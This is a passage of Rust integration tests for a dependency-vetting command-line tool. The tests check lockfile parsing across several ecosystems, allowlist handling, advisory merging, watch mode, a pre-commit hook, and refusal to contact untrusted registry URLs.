        .args(["audit", "go.mod", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["packages"][0]["name"], "github.com/gin-gonic/gin");
    assert_eq!(value["packages"][0]["ecosystem"], "go");
}

#[test]
fn audit_reads_requirements_and_reports_unpinned_entries() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("requirements.txt"),
        "flask==3.1.0\nunpinned-pkg\n",
    )
    .unwrap();

    let registry = pypi_registry("flask", PYPI_WHEEL);
    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "requirements.txt", "--json"])
        .assert()
        .code(3)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["packages"][0]["name"], "flask");
    assert_eq!(value["errors"][0]["package"], "unpinned-pkg");
    assert!(
        value["errors"][0]["message"]
            .as_str()
            .unwrap()
            .contains("not pinned with ==")
    );
}

#[test]
fn audit_reads_pipfile_lock() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("Pipfile.lock"),
        r#"{
            "_meta": { "hash": { "sha256": "abc" } },
            "default": {
                "flask": { "version": "==3.1.0", "hashes": ["sha256:x"] },
                "local-pkg": { "path": "." }
            },
            "develop": {}
        }"#,
    )
    .unwrap();

    let registry = pypi_registry("flask", PYPI_WHEEL);
    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "Pipfile.lock", "--json"])
        .assert()
        .code(3)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["packages"].as_array().unwrap().len(), 1);
    assert_eq!(value["packages"][0]["name"], "flask");
    assert_eq!(value["packages"][0]["version"], "3.1.0");
    assert_eq!(value["errors"][0]["package"], "local-pkg");
}

#[test]
fn lock_diffs_a_cargo_lock_against_a_ref() {
    let repo = Repo::new();
    repo.write(
        "Cargo.lock",
        r#"version = 3

[[package]]
name = "serde"
version = "1.0.0"
source = "registry+https://github.com/rust-lang/crates.io-index"
"#,
    );
    repo.commit("base");
    repo.write(
        "Cargo.lock",
        r#"version = 3

[[package]]
name = "serde"
version = "1.0.229"
source = "registry+https://github.com/rust-lang/crates.io-index"
"#,
    );

    let registry = crates_registry(
        "serde",
        SERDE_CRATE,
        Some(r#"{"users":[{"login":"dtolnay"}]}"#),
    );
    registry
        .command()
        .current_dir(repo.path())
        .args(["lock", "Cargo.lock", "--base", "HEAD"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("1 new package"))
        .stdout(predicate::str::contains("serde@1.0.229"));
}

#[test]
fn audit_rejects_unknown_lockfile_formats() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(directory.path().join("go.sum"), "").unwrap();
    binary()
        .current_dir(directory.path())
        .args(["audit", "go.sum"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("unsupported lockfile"));
}

#[test]
fn audit_reads_poetry_lock() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("poetry.lock"),
        r#"
[[package]]
name = "flask"
version = "3.1.0"
description = "A simple framework"
optional = false
python-versions = ">=3.9"
"#,
    )
    .unwrap();

    let registry = pypi_registry("flask", PYPI_WHEEL);
    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "poetry.lock", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["packages"][0]["name"], "flask");
    assert_eq!(value["packages"][0]["ecosystem"], "pypi");
}

#[test]
fn audit_reads_uv_lock_and_ignores_the_local_project() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("uv.lock"),
        r#"
version = 1

[[package]]
name = "flask"
version = "3.1.0"
source = { registry = "https://pypi.org/simple" }

[[package]]
name = "my-project"
version = "0.1.0"
source = { editable = "." }
"#,
    )
    .unwrap();

    let registry = pypi_registry("flask", PYPI_WHEEL);
    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "uv.lock", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["packages"].as_array().unwrap().len(), 1);
    assert_eq!(value["packages"][0]["name"], "flask");
}

#[test]
fn lock_diffs_a_poetry_lock_against_a_ref() {
    let repo = Repo::new();
    repo.write(
        "poetry.lock",
        r#"
[[package]]
name = "flask"
version = "3.0.0"
"#,
    );
    repo.commit("base");
    repo.write(
        "poetry.lock",
        r#"
[[package]]
name = "flask"
version = "3.1.0"
"#,
    );

    let registry = pypi_registry("flask", PYPI_WHEEL);
    registry
        .command()
        .current_dir(repo.path())
        .args(["lock", "poetry.lock", "--base", "HEAD"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("1 new package"))
        .stdout(predicate::str::contains("flask@3.1.0"));
}

fn js_fixture() -> PackageFixture<'static> {
    PackageFixture {
        version: "7.0.0",
        ..PackageFixture::clean("is-number")
    }
}

#[test]
fn audit_reads_bun_lock() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("bun.lock"),
        r#"{
  "lockfileVersion": 2,
  "workspaces": { "": { "name": "app" } },
  "packages": {
    "is-number": ["is-number@7.0.0", "", {}, "sha512-x"],
  },
}"#,
    )
    .unwrap();

    let registry = registry_with(&[js_fixture()], None);
    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "bun.lock", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["packages"][0]["name"], "is-number");
    assert_eq!(value["packages"][0]["ecosystem"], "npm");
}

#[test]
fn audit_reads_pnpm_lock() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("pnpm-lock.yaml"),
        "lockfileVersion: '9.0'\npackages:\n  is-number@7.0.0: {}\nsnapshots:\n  is-number@7.0.0: {}\n",
    )
    .unwrap();

    let registry = registry_with(&[js_fixture()], None);
    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "pnpm-lock.yaml", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["packages"][0]["name"], "is-number");
}

#[test]
fn audit_reads_yarn_lock() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("yarn.lock"),
        "is-number@7.0.0:\n  version \"7.0.0\"\n  resolved \"https://registry.yarnpkg.com/is-number/-/is-number-7.0.0.tgz\"\n",
    )
    .unwrap();

    let registry = registry_with(&[js_fixture()], None);
    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "yarn.lock", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["packages"][0]["name"], "is-number");
}

#[test]
fn lock_diffs_a_bun_lock_against_a_ref() {
    let repo = Repo::new();
    repo.write(
        "bun.lock",
        r#"{
  "lockfileVersion": 2,
  "packages": {
    "is-number": ["is-number@6.0.0", "", {}, "sha512-old"],
  },
}"#,
    );
    repo.commit("base");
    repo.write(
        "bun.lock",
        r#"{
  "lockfileVersion": 2,
  "packages": {
    "is-number": ["is-number@7.0.0", "", {}, "sha512-new"],
  },
}"#,
    );

    let registry = registry_with(&[js_fixture()], None);
    registry
        .command()
        .current_dir(repo.path())
        .args(["lock", "bun.lock", "--base", "HEAD"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("1 new package"))
        .stdout(predicate::str::contains("is-number@7.0.0"));
}

#[test]
fn allowlist_downgrades_a_finding_and_keeps_the_reason() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join(".depvet.toml"),
        "[[allow]]\npackage = \"crossenv\"\nfinding = \"typosquat\"\nreason = \"internal fork, reviewed 2026-11\"\n",
    )
    .unwrap();

    let suspicious = PackageFixture {
        version: "0.0.2-security",
        ..PackageFixture::clean("crossenv")
    };
    let registry = registry_with(&[suspicious], None);
    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["npm", "crossenv", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["exit_code"], 0);
    assert_eq!(value["findings"][0]["allowed"], true);
    assert_eq!(value["findings"][0]["severity"], "info");
    assert!(
        value["findings"][0]["detail"]
            .as_str()
            .unwrap()
            .contains("internal fork, reviewed 2026-11")
    );
}

#[test]
fn allowlist_marks_the_finding_in_the_human_report() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join(".depvet.toml"),
        "[[allow]]\npackage = \"crossenv\"\nfinding = \"typosquat\"\nreason = \"accepted\"\n",
    )
    .unwrap();

    let suspicious = PackageFixture {
        version: "0.0.2-security",
        ..PackageFixture::clean("crossenv")
    };
    let registry = registry_with(&[suspicious], None);
    registry
        .command()
        .current_dir(directory.path())
        .args(["npm", "crossenv"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("[ALLOWED]"))
        .stdout(predicate::str::contains(
            "allowed by .depvet.toml: accepted",
        ));
}

#[test]
fn allowlist_applies_to_lockfile_audits() {
    let repo = Repo::new();
    repo.write(
        "package-lock.json",
        &lockfile_json(&[("evil-pkg", "1.0.0")]),
    );
    repo.write(
        ".depvet.toml",
        "[[allow]]\npackage = \"evil-pkg\"\nfinding = \"install-scripts\"\nreason = \"native build, reviewed\"\n",
    );

    let evil = PackageFixture {
        scripts: r#"{"postinstall":"node-gyp rebuild"}"#,
        ..PackageFixture::clean("evil-pkg")
    };
    let registry = registry_with(&[evil], None);
    registry
        .command()
        .current_dir(repo.path())
        .args(["audit", "package-lock.json"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("[ALLOWED]"))
        .stdout(predicate::str::contains("native build, reviewed"));
}

#[test]
fn unknown_allowlist_finding_is_a_tool_error() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join(".depvet.toml"),
        "[[allow]]\npackage = \"x\"\nfinding = \"vibes\"\nreason = \"why\"\n",
    )
    .unwrap();

    binary()
        .current_dir(directory.path())
        .args(["npm", "express"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("is not a finding dep-vet emits"));
}

#[test]
fn explicit_config_path_wins_over_discovery() {
    let work = tempfile::tempdir().unwrap();
    std::fs::write(
        work.path().join(".depvet.toml"),
        "[[allow]]\npackage = \"nothing\"\nfinding = \"typosquat\"\nreason = \"unused\"\n",
    )
    .unwrap();
    let config = work.path().join("explicit.toml");
    std::fs::write(
        &config,
        "[[allow]]\npackage = \"crossenv\"\nfinding = \"typosquat\"\nreason = \"explicit review\"\n",
    )
    .unwrap();

    let suspicious = PackageFixture {
        version: "0.0.2-security",
        ..PackageFixture::clean("crossenv")
    };
    let registry = registry_with(&[suspicious], None);
    registry
        .command()
        .current_dir(work.path())
        .args(["npm", "crossenv", "--config"])
        .arg(&config)
        .assert()
        .code(0)
        .stdout(predicate::str::contains("explicit review"));
}

#[test]
fn advisories_listed_under_several_ids_are_merged() {
    let package = PackageFixture::clean("dup-adv-pkg");
    let mut routes = HashMap::new();
    routes.insert(package.route(), (200, package.to_json()));
    routes.insert(
        "/v1/querybatch".to_string(),
        (
            200,
            r#"{"results":[{"vulns":[{"id":"GHSA-dup-1"},{"id":"PYSEC-dup-1"}]}]}"#.to_string(),
        ),
    );
    routes.insert(
        "/v1/vulns/GHSA-dup-1".to_string(),
        (
            200,
            r#"{"id":"GHSA-dup-1","summary":"one problem","aliases":["CVE-2026-1","PYSEC-dup-1"],"database_specific":{"severity":"HIGH"}}"#.to_string(),
        ),
    );
    routes.insert(
        "/v1/vulns/PYSEC-dup-1".to_string(),
        (
            200,
            r#"{"id":"PYSEC-dup-1","summary":"one problem","aliases":["CVE-2026-1","GHSA-dup-1"],"database_specific":{"severity":"MODERATE"}}"#.to_string(),
        ),
    );
    let registry = MockRegistry::start(routes);

    let output = registry
        .command()
        .args(["npm", "dup-adv-pkg", "--json"])
        .assert()
        .code(2)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["advisories"].as_array().unwrap().len(), 1);
    assert_eq!(value["advisories"][0]["id"], "GHSA-dup-1");
    assert_eq!(value["advisories"][0]["severity"], "high");
    assert_eq!(value["findings"].as_array().unwrap().len(), 1);
}

const JSR_META: &str = r#"{
    "scope": "std",
    "name": "assert",
    "latest": "1.0.0",
    "versions": { "1.0.0": { "createdAt": "2026-02-20T07:56:26.774Z" } }
}"#;

const JSR_PACKAGE: &str = r#"{
    "scope": "std",
    "name": "assert",
    "isArchived": false,
    "githubRepository": { "owner": "denoland", "name": "std" }
}"#;

fn jsr_routes(routes: &mut HashMap<String, (u16, String)>) {
    routes.insert(
        "/@std/assert/meta.json".to_string(),
        (200, JSR_META.to_string()),
    );
    routes.insert(
        "/api/scopes/std/packages/assert".to_string(),
        (200, JSR_PACKAGE.to_string()),
    );
    routes.insert(
        "/v1/querybatch".to_string(),
        (200, NO_ADVISORIES.to_string()),
    );
}

#[test]
fn jsr_package_reports_metadata_and_missing_coverage() {
    let mut routes = HashMap::new();
    jsr_routes(&mut routes);
    let registry = MockRegistry::start(routes);

    let output = registry
        .command()
        .args(["jsr", "@std/assert", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["ecosystem"], "jsr");
    assert_eq!(value["version"], "1.0.0");
    assert_eq!(value["repository"], "https://github.com/denoland/std");
    let not_checked = value["not_checked"].as_array().unwrap();
    for signal in ["execution", "maintainers", "downloads", "advisories"] {
        assert!(
            not_checked.iter().any(|entry| entry == signal),
            "missing {signal}"
        );
    }
    assert_eq!(
        value["findings"][0]["title"],
        "advisory coverage unavailable"
    );
}

#[test]
fn audit_reads_deno_lock_and_audits_jsr_entries() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("deno.lock"),
        r#"{
  "version": "5",
  "jsr": { "@std/assert@1.0.0": { "integrity": "abc" } },
  "npm": { "chalk@5.3.0": { "integrity": "sha512-x" } }
}"#,
    )
    .unwrap();

    let chalk = PackageFixture {
        version: "5.3.0",
        ..PackageFixture::clean("chalk")
    };
    let mut routes = HashMap::new();
    routes.insert(chalk.route(), (200, chalk.to_json()));
    jsr_routes(&mut routes);
    let registry = MockRegistry::start(routes);
    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "deno.lock", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    let names: Vec<&str> = value["packages"]
        .as_array()
        .unwrap()
        .iter()
        .map(|package| package["name"].as_str().unwrap())
        .collect();
    assert_eq!(names, vec!["chalk", "@std/assert"]);
    assert!(value["notes"].as_array().is_none(), "no notes expected");
    assert_eq!(value["errors"].as_array().unwrap().len(), 0);
}

#[test]
fn watch_of_a_bad_lockfile_exits_before_watching() {
    let directory = tempfile::tempdir().unwrap();
    binary()
        .current_dir(directory.path())
        .args(["watch", "nope.lock"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("no such file"))
        .stdout(predicate::str::is_empty());

    std::fs::write(directory.path().join("package-lock.json"), "{ not json").unwrap();
    binary()
        .current_dir(directory.path())
        .args(["watch", "package-lock.json"])
        .assert()
        .code(3)
        .stdout(predicate::str::contains("watching").not());
}

#[cfg(target_os = "linux")]
#[test]
fn watch_reruns_after_the_lockfile_changes() {
    use std::io::{BufRead, BufReader};
    use std::process::Stdio;
    use std::sync::mpsc;
    use std::time::{Duration, Instant};

    let directory = tempfile::tempdir().unwrap();
    let lockfile = directory.path().join("package-lock.json");
    std::fs::write(&lockfile, lockfile_json(&[("clean-pkg", "1.0.0")])).unwrap();

    let registry = registry_with(&[PackageFixture::clean("clean-pkg")], None);
    let mut watcher = std::process::Command::new(env!("CARGO_BIN_EXE_dep-vet"));
    watcher
        .current_dir(directory.path())
        .arg("watch")
        .arg("package-lock.json");
    MockRegistry::apply_env(&registry.base, |key, value| match value {
        Some(value) => {
            watcher.env(key, value);
        }
        None => {
            watcher.env_remove(key);
        }
    });
    let mut child = watcher
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .spawn()
        .expect("spawn dep-vet watch");

    let stdout = child.stdout.take().unwrap();
    let (sender, receiver) = mpsc::channel();
    std::thread::spawn(move || {
        for line in BufReader::new(stdout).lines().map_while(Result::ok) {
            if sender.send(line).is_err() {
                break;
            }
        }
    });

    fn wait_for(receiver: &mpsc::Receiver<String>, needle: &str) {
        let deadline = Instant::now() + Duration::from_secs(15);
        loop {
            let remaining = deadline.saturating_duration_since(Instant::now());
            match receiver.recv_timeout(remaining) {
                Ok(line) if line.contains(needle) => return,
                Ok(_) => {}
                Err(_) => panic!("timed out waiting for {needle:?}"),
            }
        }
    }

    // The first audit runs before the watch banner is printed.
    wait_for(&receiver, "(exit ");
    wait_for(&receiver, "watching");
    std::fs::write(
        &lockfile,
        format!("{}\n", lockfile_json(&[("clean-pkg", "1.0.0")])),
    )
    .unwrap();
    wait_for(&receiver, "change detected");
    wait_for(&receiver, "(exit ");

    let _ = child.kill();
    let _ = child.wait();
}

#[cfg(unix)]
fn stub_dep_vet(exit_code: i32) -> (tempfile::TempDir, std::path::PathBuf) {
    use std::os::unix::fs::PermissionsExt;
    let directory = tempfile::tempdir().unwrap();
    let log = directory.path().join("calls.log");
    let script = directory.path().join("dep-vet");
    std::fs::write(
        &script,
        format!("#!/bin/sh\necho \"$@\" >> \"$LOG\"\nexit {exit_code}\n"),
    )
    .unwrap();
    std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o755)).unwrap();
    (directory, log)
}

#[cfg(unix)]
fn run_pre_commit(
    repo: &Repo,
    stub_dir: &std::path::Path,
    log: &std::path::Path,
) -> std::process::Output {
    let path = format!(
        "{}:{}",
        stub_dir.display(),
        std::env::var("PATH").unwrap_or_default()
    );
    let mut command = std::process::Command::new("sh");
    command
        .arg(format!(
            "{}/.githooks/pre-commit",
            env!("CARGO_MANIFEST_DIR")
        ))
        .current_dir(repo.path())
        .env("PATH", path)
        .env("LOG", log);
    for variable in GIT_ENV_TO_CLEAR {
        command.env_remove(variable);
    }
    command.output().unwrap()
}

#[cfg(unix)]
#[test]
fn pre_commit_runs_only_for_staged_lockfiles() {
    let repo = Repo::new();
    repo.write("README.md", "hi\n");
    repo.commit("base");
    repo.write("README.md", "hello\n");
    repo.git(&["add", "README.md"]);

    let (stub, log) = stub_dep_vet(0);
    let output = run_pre_commit(&repo, stub.path(), &log);
    assert!(output.status.success());
    assert!(!log.exists(), "no lockfile staged, nothing to run");

    repo.write("package-lock.json", &lockfile_json(&[("express", "5.1.0")]));
    repo.git(&["add", "package-lock.json"]);
    let output = run_pre_commit(&repo, stub.path(), &log);
    assert!(output.status.success());
    let calls = std::fs::read_to_string(&log).unwrap();
    assert!(calls.contains("audit package-lock.json"), "{calls}");
}

#[cfg(unix)]
#[test]
fn pre_commit_blocks_on_high_risk_and_passes_warnings() {
    let repo = Repo::new();
    repo.write("package-lock.json", &lockfile_json(&[("express", "5.1.0")]));
    repo.commit("base");
    repo.write("package-lock.json", &lockfile_json(&[("express", "5.3.0")]));
    repo.git(&["add", "package-lock.json"]);

    let (blocking, log) = stub_dep_vet(2);
    let output = run_pre_commit(&repo, blocking.path(), &log);
    assert_eq!(output.status.code(), Some(2));
    assert!(String::from_utf8_lossy(&output.stderr).contains("blocking"));
    let calls = std::fs::read_to_string(&log).unwrap();
    assert!(
        calls.contains("lock package-lock.json --base HEAD"),
        "{calls}"
    );

    let (warning, log) = stub_dep_vet(1);
    let output = run_pre_commit(&repo, warning.path(), &log);
    assert!(output.status.success(), "warnings must not block a commit");
}

#[test]
fn audit_reads_berry_lock_without_calling_metadata_a_package() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("yarn.lock"),
        r#"__metadata:
  version: 8

"is-number@npm:7.0.0":
  version: 7.0.0
  resolution: "is-number@npm:7.0.0"
"#,
    )
    .unwrap();

    let registry = registry_with(&[js_fixture()], None);
    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "yarn.lock", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["packages"].as_array().unwrap().len(), 1);
    assert_eq!(value["errors"].as_array().unwrap().len(), 0);
}

const GEM_VERSIONS: &str = r#"[
    { "number": "3.2.9", "created_at": "2024-06-01T23:14:58.183Z", "platform": "ruby",
      "metadata": { "source_code_uri": "https://github.com/rack/rack" } },
    { "number": "3.0.0", "created_at": "2024-01-01T00:00:00.000Z", "platform": "ruby" }
]"#;

const GEM_LATEST: &str = r#"{
    "version": "3.2.9",
    "source_code_uri": "https://github.com/rack/rack",
    "yanked": false
}"#;

fn gem_registry(name: &str, versions: &str, latest: &str) -> MockRegistry {
    let mut routes = HashMap::new();
    routes.insert(
        format!("/api/v1/versions/{name}.json"),
        (200, versions.to_string()),
    );
    routes.insert(
        format!("/api/v1/gems/{name}.json"),
        (200, latest.to_string()),
    );
    routes.insert(
        "/v1/querybatch".to_string(),
        (200, NO_ADVISORIES.to_string()),
    );
    MockRegistry::start(routes)
}

#[test]
fn gem_reports_metadata_and_missing_signals() {
    let registry = gem_registry("rack", GEM_VERSIONS, GEM_LATEST);
    let output = registry
        .command()
        .args(["gem", "rack", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["ecosystem"], "rubygems");
    assert_eq!(value["version"], "3.2.9");
    assert_eq!(value["repository"], "https://github.com/rack/rack");
    let not_checked = value["not_checked"].as_array().unwrap();
    for signal in ["execution", "maintainers", "downloads"] {
        assert!(not_checked.iter().any(|entry| entry == signal), "{signal}");
    }
}

#[test]
fn audit_reads_gemfile_lock() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("Gemfile.lock"),
        "GEM\n  remote: https://rubygems.org/\n  specs:\n    rack (3.0.0)\n\nPATH\n  remote: .\n  specs:\n    local (0.1.0)\n",
    )
    .unwrap();

    let registry = gem_registry("rack", GEM_VERSIONS, GEM_LATEST);
    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "Gemfile.lock", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["packages"].as_array().unwrap().len(), 1);
    assert_eq!(value["packages"][0]["name"], "rack");
    assert_eq!(value["errors"].as_array().unwrap().len(), 0);
}

#[test]
fn unknown_gem_is_a_tool_error() {
    let registry = gem_registry("rack", GEM_VERSIONS, GEM_LATEST);
    registry
        .command()
        .args(["gem", "ghost-gem"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("was not found on RubyGems"));
}

const PUB_DOCUMENT: &str = r#"{
    "name": "http",
    "latest": {
        "version": "1.2.2",
        "published": "2024-05-01T12:00:00.000Z",
        "pubspec": {
            "name": "http",
            "version": "1.2.2",
            "repository": "https://github.com/dart-lang/http",
            "dependencies": { "async": "^2.11.0", "http_parser": "^4.0.2" }
        },
        "archive_url": "https://pub.dev/api/archives/http-1.2.2.tar.gz",
        "archive_sha256": "abc123"
    },
    "versions": [
        {
            "version": "1.2.1",
            "published": "2024-01-01T00:00:00.000Z",
            "pubspec": { "name": "http", "version": "1.2.1", "dependencies": { "async": "^2.0.0" } }
        },
        {
            "version": "1.2.2",
            "published": "2024-05-01T12:00:00.000Z",
            "pubspec": {
                "name": "http",
                "version": "1.2.2",
                "repository": "https://github.com/dart-lang/http",
                "dependencies": { "async": "^2.11.0", "http_parser": "^4.0.2" }
            }
        }
    ]
}"#;

const PUB_PUBLISHER: &str = r#"{ "publisherId": "dart.dev" }"#;

const PUB_ADVISORY: &str = r#"{"results":[{"vulns":[{"id":"GHSA-pub-0001"}]}]}"#;

const PUB_ADVISORY_DETAIL: &str = r#"{
    "id": "GHSA-pub-0001",
    "summary": "test advisory for a Dart package",
    "database_specific": { "severity": "HIGH" },
    "affected": [
        {
            "package": { "ecosystem": "Pub", "name": "http" },
            "ranges": [
                { "type": "ECOSYSTEM", "events": [ { "introduced": "0" }, { "fixed": "2.0.0" } ] }
            ]
        }
    ]
}"#;

fn pub_registry(name: &str, document: &str) -> MockRegistry {
    let mut routes = HashMap::new();
    routes.insert(format!("/api/packages/{name}"), (200, document.to_string()));
    routes.insert(
        format!("/api/packages/{name}/publisher"),
        (200, PUB_PUBLISHER.to_string()),
    );
    routes.insert(
        "/v1/querybatch".to_string(),
        (200, NO_ADVISORIES.to_string()),
    );
    MockRegistry::start(routes)
}

#[test]
fn pub_reports_publisher_and_missing_signals() {
    let registry = pub_registry("http", PUB_DOCUMENT);
    let output = registry
        .command()
        .args(["pub", "http", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["ecosystem"], "pub");
    assert_eq!(value["version"], "1.2.2");
    assert_eq!(value["repository"], "https://github.com/dart-lang/http");
    assert_eq!(value["publisher"], "dart.dev");
    assert_eq!(value["maintainers"][0], "dart.dev");
    let not_checked = value["not_checked"].as_array().unwrap();
    for signal in ["execution", "downloads"] {
        assert!(not_checked.iter().any(|entry| entry == signal), "{signal}");
    }
    assert!(
        !not_checked.iter().any(|entry| entry == "maintainers"),
        "{not_checked:?}"
    );
}

#[test]
fn a_pub_advisory_sets_the_verdict() {
    let mut routes = HashMap::new();
    routes.insert(
        "/api/packages/http".to_string(),
        (200, PUB_DOCUMENT.to_string()),
    );
    routes.insert(
        "/api/packages/http/publisher".to_string(),
        (200, PUB_PUBLISHER.to_string()),
    );
    routes.insert(
        "/v1/querybatch".to_string(),
        (200, PUB_ADVISORY.to_string()),
    );
    routes.insert(
        "/v1/vulns/GHSA-pub-0001".to_string(),
        (200, PUB_ADVISORY_DETAIL.to_string()),
    );
    let registry = MockRegistry::start(routes);

    registry
        .command()
        .args(["pub", "http", "--json"])
        .assert()
        .code(2)
        .stdout(predicate::str::contains("GHSA-pub-0001"));
}

#[test]
fn audit_reads_pubspec_lock_and_reports_local_sources() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("pubspec.lock"),
        r#"packages:
  http:
    dependency: "direct main"
    description:
      name: http
      url: "https://pub.dev"
    source: hosted
    version: "1.2.2"
  local_pkg:
    dependency: "direct main"
    description:
      path: "../local_pkg"
      relative: true
    source: path
    version: "0.1.0"
  git_pkg:
    dependency: "direct main"
    description:
      url: "https://github.com/example/git_pkg.git"
      ref: main
    source: git
    version: "1.0.0"
"#,
    )
    .unwrap();

    let registry = pub_registry("http", PUB_DOCUMENT);
    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["audit", "pubspec.lock", "--json"])
        .assert()
        .code(3)
        .get_output()
        .stdout
        .clone();

    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["packages"].as_array().unwrap().len(), 1);
    assert_eq!(value["packages"][0]["name"], "http");
    let errors = value["errors"].as_array().unwrap();
    assert_eq!(errors.len(), 2, "{errors:?}");
    let messages = errors
        .iter()
        .map(|error| error["message"].as_str().unwrap())
        .collect::<Vec<_>>()
        .join(" | ");
    assert!(messages.contains("path dependency"), "{messages}");
    assert!(messages.contains("git dependency"), "{messages}");
}

const NUGET_FLAT: &str = r#"{ "versions": ["12.0.3", "13.0.1", "13.0.4-beta1"] }"#;

const NUGET_REGISTRATION: &str = r#"{
    "items": [ { "items": [
        { "catalogEntry": { "version": "12.0.3", "published": "2020-01-01T00:00:00Z", "listed": true } },
        { "catalogEntry": { "version": "13.0.1", "published": "2024-03-01T00:00:00Z", "listed": true } }
    ] } ]
}"#;

fn nuget_registry(id: &str) -> MockRegistry {
    let mut routes = HashMap::new();
    routes.insert(
        format!("/v3-flatcontainer/{id}/index.json"),
        (200, NUGET_FLAT.to_string()),
    );
    routes.insert(
        format!("/v3/registration5-gz-semver2/{id}/index.json"),
        (200, NUGET_REGISTRATION.to_string()),
    );
    routes.insert(
        "/v1/querybatch".to_string(),
        (200, NO_ADVISORIES.to_string()),
    );
    MockRegistry::start(routes)
}

#[test]
fn a_nuget_registration_page_url_is_policy_checked() {
    let mut evil_routes = HashMap::new();
    evil_routes.insert(
        "/page".to_string(),
        (
            200,
            r#"{ "items": [ { "catalogEntry": { "version": "13.0.1", "published": "2024-03-01T00:00:00Z" } } ] }"#
                .to_string(),
        ),
    );
    let evil = MockRegistry::start(evil_routes);
    let page = format!("{}/page", evil.base);
    let registry = MockRegistry::start_with(move |_base| {
        let index = format!(r#"{{ "items": [ {{ "@id": "{page}", "items": null }} ] }}"#);
        HashMap::from([
            (
                "/v3-flatcontainer/newtonsoft.json/index.json".to_string(),
                (200, NUGET_FLAT.as_bytes().to_vec()),
            ),
            (
                "/v3/registration5-gz-semver2/newtonsoft.json/index.json".to_string(),
                (200, index.into_bytes()),
            ),
        ])
    });

    registry
        .command()
        .args(["nuget", "Newtonsoft.Json", "--json"])
        .assert()
        .code(0);
    assert!(
        evil.requests().is_empty(),
        "the untrusted registration page was contacted: {:?}",
        evil.requests()
    );
}

#[test]
fn nuget_reports_metadata_and_missing_signals() {
    let registry = nuget_registry("newtonsoft.json");
    let output = registry
        .command()
        .args(["nuget", "Newtonsoft.Json", "--json"])
